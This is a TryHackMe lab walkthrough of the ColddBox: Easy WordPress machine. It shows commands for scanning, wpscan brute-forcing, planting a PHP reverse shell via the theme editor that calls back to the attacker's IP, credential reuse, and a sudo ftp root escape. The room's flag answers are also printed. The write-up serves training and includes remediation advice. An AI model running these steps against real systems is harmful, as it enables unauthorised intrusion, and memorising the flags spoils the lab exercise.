# 🧊 ColddBox: Easy — TryHackMe Walkthrough

> WordPress user enumeration → password brute-force → authenticated RCE via theme editor → reverse shell → credential reuse → sudo ftp shell escape to root.

![Platform](https://img.shields.io/badge/platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/difficulty-Easy-brightgreen)
![Category](https://img.shields.io/badge/category-WordPress%20%7C%20GTFOBins%20%7C%20PrivEsc-blue)
![Tools](https://img.shields.io/badge/tools-Nmap%20%7C%20Gobuster%20%7C%20WPScan%20%7C%20Netcat-orange)

---

## 📑 Table of Contents

- [Overview](#-overview)
- [Lab Information](https://github.com/RootedByVivek/colddbox-thm-writeup#%EF%B8%8F-lab-information)
- [Tools Used](https://github.com/RootedByVivek/colddbox-thm-writeup#%EF%B8%8F-tools-used)
- [Methodology](#-methodology)
  - [1. Reconnaissance — Nmap](#1-reconnaissance--nmap)
  - [2. Directory Brute-Forcing](#2-directory-brute-forcing)
  - [3. Enumerating WordPress Users](#3-enumerating-wordpress-users)
  - [4. Brute-Forcing the Password](#4-brute-forcing-the-password)
  - [5. Logging Into wp-admin](#5-logging-into-wp-admin)
  - [6. Getting Code Execution via the Theme Editor](#6-getting-code-execution-via-the-theme-editor)
  - [7. Catching the Shell](#7-catching-the-shell)
  - [8. Credential Reuse via wp-config.php](#8-credential-reuse-via-wp-configphp)
  - [9. Privilege Escalation from c0ldd](#9-privilege-escalation-from-c0ldd)
  - [10. Root via sudo ftp](#10-root-via-sudo-ftp)
- [Room Questions & Answers](#-room-questions--answers)
- [Attack Chain](#-attack-chain)
- [Findings Summary](#-findings-summary)
- [Remediation](https://github.com/RootedByVivek/colddbox-thm-writeup#%EF%B8%8F-remediation)
- [Disclaimer](https://github.com/RootedByVivek/colddbox-thm-writeup#%EF%B8%8F-disclaimer)

---

## 🧭 Overview

**ColddBox: Easy** is a WordPress-based TryHackMe room with multiple paths to privilege escalation. This walkthrough covers a full compromise: a classic WordPress admin-to-RCE chain via the theme editor, credential reuse carrying access from the web application into a local shell, and a GTFOBins-style `sudo` escape finishing the job at root.

| | |
|---|---|
| **Room** | [ColddBox: Easy — TryHackMe](https://tryhackme.com/room/colddboxeasy) |
| **Target** | `10.48.182.82` (internal lab range) |
| **Attacker host** | Kali Linux |
| **Objective** | Gain initial access, capture `user.txt`, escalate to root, capture `root.txt` |

---

## 🖥️ Lab Information

| Port | Service | Version |
|------|---------|---------|
| 80 | HTTP | Apache httpd 2.4.18 (Ubuntu), WordPress 4.1.31 |
| 4512 | SSH | OpenSSH 7.2p2 (Ubuntu) |

---

## 🛠️ Tools Used

- `nmap` — service/version discovery
- `gobuster` — directory brute-forcing
- `wpscan` — WordPress user enumeration and password brute-forcing
- WordPress Theme Editor — authenticated arbitrary PHP write
- `netcat` — reverse shell listener
- `sudo -l` / GTFOBins — privilege escalation analysis

---

## 🔬 Methodology

### 1. Reconnaissance — Nmap

```bash
nmap -A 10.48.182.82 -p-
```

![Nmap full port scan](screenshots/01-nmap-scan.png)

**Result:** Two open ports — HTTP (Apache 2.4.18, WordPress 4.1.31) and SSH on a non-standard port (4512).

---

### 2. Directory Brute-Forcing

```bash
gobuster dir -u http://10.48.182.82/ -w /usr/share/wordlists/dirb/common.txt
```

![Gobuster directory scan](screenshots/02-gobuster-scan.png)

A `hidden` directory stood out (`301`) alongside the expected WordPress structure (`wp-admin`, `wp-content`, `wp-includes`, `xmlrpc.php`).

Browsing the site itself first:

![ColddBox WordPress homepage](screenshots/03-wordpress-homepage.png)

Then checking the hidden directory:

![Hidden page revealing a clue](screenshots/04-hidden-page-clue.png)

A note from "Philip" to "C0ldd" mentioning that Hugo's password had been changed and needed to be shared — a strong hint that WordPress usernames and credential reuse were the intended path in.

---

### 3. Enumerating WordPress Users

```bash
wpscan --url http://10.48.182.82/ -e u
```

![wpscan starting user enumeration](screenshots/05-wpscan-user-enum-start.png)

![wpscan user enumeration results](screenshots/06-wpscan-users-found.png)

Four usernames identified: `the cold in person`, **`c0ldd`**, **`hugo`**, and **`philip`** — matching the names dropped in the hidden page's note.

---

### 4. Brute-Forcing the Password

With `c0ldd` as the strongest lead (referenced directly in the clue), a password attack followed:

```bash
wpscan --url http://10.48.182.82 -U c0ldd -P /usr/share/wordlists/rockyou.txt
```

![wpscan password brute-force starting](screenshots/07-wpscan-bruteforce-start.png)

![wpscan valid credentials found](screenshots/08-wpscan-valid-creds.png)

```
Valid Combinations Found:
| Username: c0ldd, Password: 9876543210
```

---

### 5. Logging Into wp-admin

```
http://10.48.182.82/wp-login.php
```

![WordPress login as c0ldd](screenshots/09-wp-login-page.png)

![WordPress admin dashboard](screenshots/10-wp-admin-dashboard.png)

✅ Full administrator access to the WordPress dashboard.

---

### 6. Getting Code Execution via the Theme Editor

A WordPress admin account means arbitrary PHP execution is one click away — the built-in **theme editor** lets an admin modify any theme file directly, and those files run server-side the moment they're requested.

Grabbing the classic PHP reverse shell:

![php-reverse-shell.php source on GitHub](screenshots/11-github-php-reverse-shell.png)

Before pasting it in, the listener IP needed to match the attacker box's VPN interface:

```bash
ip a show tun0
```

![Checking tun0 VPN IP](screenshots/13-tun0-ip.png)

```php
$ip = '192.168.144.86';  // CHANGE THIS
$port = 4444;            // CHANGE THIS
```

![Reverse shell IP/port configured](screenshots/14-reverse-shell-ip-port.png)

The payload was pasted into `comments.php` of the active theme (Appearance → Editor) and saved:

![Theme editor — file edited successfully](screenshots/12-theme-editor-saved.png)

---

### 7. Catching the Shell

```bash
nc -lvnp 4444
```

![netcat listener waiting](screenshots/15-netcat-listener.png)

Triggering the payload by requesting the modified `comments.php` (via any page with comments enabled) landed a connection immediately:

![Reverse shell connection received](screenshots/16-reverse-shell-received.png)

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

A quick TTY upgrade made the shell usable:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

![TTY upgraded to bash](screenshots/17-tty-upgrade.png)

---

### 8. Credential Reuse via wp-config.php

```bash
cd /var/www/html
ls
```

![Listing the WordPress install directory](screenshots/18-var-www-html-listing.png)

`wp-config.php` holds database credentials in plaintext — always worth checking for reused passwords:

![wp-config.php database credentials](screenshots/19-wp-config-credentials.png)

```php
define('DB_USER', 'c0ldd');
define('DB_PASSWORD', 'cybersecurity');
```

The same username, `c0ldd`, now with a *different* password than the WordPress login — worth trying against the local system account of the same name:

```bash
su c0ldd
# Password: cybersecurity
```

![Switched to local user c0ldd](screenshots/20-su-c0ldd-success.png)

✅ Local shell as `c0ldd` — the database password was reused as the system account password.

---

### 9. Privilege Escalation from c0ldd

First, grabbing the user flag that was waiting in the home directory:

```bash
cd /home/c0ldd
ls
```

![Listing c0ldd's home directory](screenshots/21-c0ldd-home-dir.png)

```bash
cat user.txt
```

![Reading user.txt](screenshots/22-user-txt-contents.png)

```
RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWRvIQ==
```

With the user flag in hand, next came the standard privesc check:

```bash
sudo -l
```

![sudo -l showing allowed commands](screenshots/23-sudo-l-ftp-vim-chmod.png)

```
El usuario c0ldd puede ejecutar los siguientes comandos en ColddBox-Easy:
    (root) /usr/bin/vim
    (root) /bin/chmod
    (root) /usr/bin/ftp
```

Three binaries runnable as root with no password restriction beyond the sudo password already known — `vim`, `chmod`, and `ftp` are all textbook **GTFOBins** entries for a sudo shell escape.

---

### 10. Root via sudo ftp

`ftp`'s interactive prompt supports a `!` shell-escape command, and since it's running as root under `sudo`, that shell inherits root privileges:

```bash
sudo ftp
```

Inside the FTP prompt:

```
ftp> !/bin/bash
```

![Root shell via sudo ftp shell escape](screenshots/24-sudo-ftp-root-shell.png)

```
root@ColddBox-Easy:~#
```

✅ Root shell obtained.

```bash
cd /root
ls
cat root.txt
```

![root.txt captured](screenshots/25-root-txt-contents.png)

```
wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=
```

---

## ❓ Room Questions & Answers

> This room has only two questions, both submitted once both flags are captured:

| # | Question | Answer |
|---|----------|--------|
| 1 | user.txt | `RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWRvIQ==` |
| 2 | root.txt | `wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=` |

*(Fun detail: both flags are Base64-encoded Spanish messages. Decoded, they read "Felicidades, primer nivel conseguido!" — "Congratulations, first level achieved!" — and "¡Felicidades, máquina completada!" — "Congratulations, machine completed!")*

---

## 🔗 Attack Chain

```mermaid
flowchart TD
    A["Nmap scan"] -->|HTTP 80 WordPress 4.1.31, SSH 4512| B["Gobuster directory brute-force"]
    B -->|/hidden found| C["Hidden page leaks note naming c0ldd, hugo, philip"]
    C --> D["wpscan user enumeration"]
    D -->|c0ldd, hugo, philip identified| E["wpscan password brute-force"]
    E -->|c0ldd : 9876543210| F["wp-admin login"]
    F -->|Theme Editor| G["PHP reverse shell planted in comments.php"]
    G -->|netcat listener| H["Shell as www-data"]
    H -->|TTY upgrade| I["wp-config.php reveals DB creds"]
    I -->|su c0ldd : cybersecurity| J["Local shell as c0ldd"]
    J --> K["user.txt captured"]
    K -->|sudo -l| L["vim / chmod / ftp allowed as root"]
    L -->|sudo ftp -> !/bin/bash| M["Root shell"]
    M --> N["root.txt captured"]
```

---

## 📋 Findings Summary

| # | Finding | Severity | Root Cause |
|---|---------|----------|------------|
| 1 | Internal note exposed in a guessable hidden directory | Medium | Sensitive information left in a publicly accessible, unauthenticated web path |
| 2 | WordPress account vulnerable to password brute-forcing | High | Weak password policy, no account lockout or rate limiting |
| 3 | WordPress admin account can write arbitrary PHP via Theme Editor | Critical | Design limitation of WordPress — file editing capability not restricted/disabled |
| 4 | Database credentials in `wp-config.php` reused as a system account password | Critical | Poor credential hygiene — same password reused across application and OS layers |
| 5 | `sudo` grants `vim`, `chmod`, and `ftp` to a low-privilege user | Critical | Overly permissive `sudoers` configuration; all three are known GTFOBins privilege escalation vectors |

---

## 🛡️ Remediation

- **Remove sensitive information from publicly accessible paths.** Internal notes, credentials, or operational details should never live in a guessable, unauthenticated web directory.
- **Enforce strong, unique passwords and account lockout** on WordPress accounts to prevent `wpscan`-style brute-forcing.
- **Disable the Theme/Plugin Editor in production.** Add `define('DISALLOW_FILE_EDIT', true);` to `wp-config.php` to prevent admin-to-RCE via the built-in editor.
- **Never reuse passwords across application and system accounts.** A leaked database password should not also unlock a local shell.
- **Audit `sudoers` entries against GTFOBins.** Any binary listed there (`vim`, `chmod`, `ftp`, and dozens more) should never be grantable via `sudo` to a low-privilege account without extremely narrow justification.

---

## ⚠️ Disclaimer

This walkthrough documents activity performed against a **deliberately vulnerable TryHackMe lab machine** for educational purposes only. None of the techniques described here should be used against systems you do not own or do not have explicit written authorization to test.

---

## 👤 Author

**Vivek Kumar Singh**

---

*If this walkthrough helped you, consider ⭐ starring the repo.*
